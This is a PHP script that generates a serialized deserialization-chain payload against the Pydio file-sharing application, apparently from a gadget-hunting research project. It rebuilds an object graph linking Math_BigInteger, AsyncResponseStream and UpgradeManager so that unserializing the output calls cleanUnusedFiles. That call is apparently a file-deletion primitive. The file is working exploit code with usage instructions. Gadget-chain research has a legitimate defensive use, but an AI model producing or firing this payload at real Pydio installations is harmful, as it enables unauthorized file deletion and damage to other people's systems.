<?php
/**
 * PHP deserialization-chain payload generator
 * project: pydio  chain: fd-03-biginteger-upgrademanager-cleanunusedfiles
 * chain: set -u cd "$(dirname "$0")/../.." PHP=/data/phpggc-hunt/bin/php ID=fd-03-biginteger-upgrademanager-cleanunusedfiles GEN=exh/gen/$ID.php
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-03-biginteger-upgrademanager-cleanunusedfiles.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Math_BigInteger {
    public $hex;
    public $generator;
    public $precision;
}
}

namespace Pydio\Core\Http\Response {
#[\AllowDynamicProperties]
class AsyncResponseStream {
    public $callback;
}
}

namespace Pydio\Action\Update {
#[\AllowDynamicProperties]
class UpgradeManager {
    public $installPath;
    public $workingFolder;
    public $cleanFile;
    public $markedFiles;
    public $debugMode;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Math_BigInteger'))->newInstanceWithoutConstructor();
$v1->__props = ["hex", "generator", "precision"];
$v2 = (new \ReflectionClass('Pydio\\Core\\Http\\Response\\AsyncResponseStream'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00Pydio\\Core\\Http\\Response\\AsyncResponseStream\x00callback"];
$v4 = (new \ReflectionClass('Pydio\\Action\\Update\\UpgradeManager'))->newInstanceWithoutConstructor();
$v4->__props = ["\x00Pydio\\Action\\Update\\UpgradeManager\x00installPath", "\x00Pydio\\Action\\Update\\UpgradeManager\x00workingFolder", "\x00Pydio\\Action\\Update\\UpgradeManager\x00cleanFile", "\x00Pydio\\Action\\Update\\UpgradeManager\x00markedFiles", "\x00Pydio\\Action\\Update\\UpgradeManager\x00debugMode"];
setp($v4, "installPath", "/data/phpggc-hunt/projects/pydio");
setp($v4, "workingFolder", "/data/phpggc-hunt/projects/pydio");
setp($v4, "cleanFile", "exh/proof/fd-03-list.txt");
setp($v4, "markedFiles", []);
setp($v4, "debugMode", false);
setp($v2, "callback", [0 => $v4, 1 => "cleanUnusedFiles"]);
setp($v1, "hex", $v2);
setp($v1, "generator", "mt_rand");
setp($v1, "precision", -1);

echo hunt_ws($v1);
}
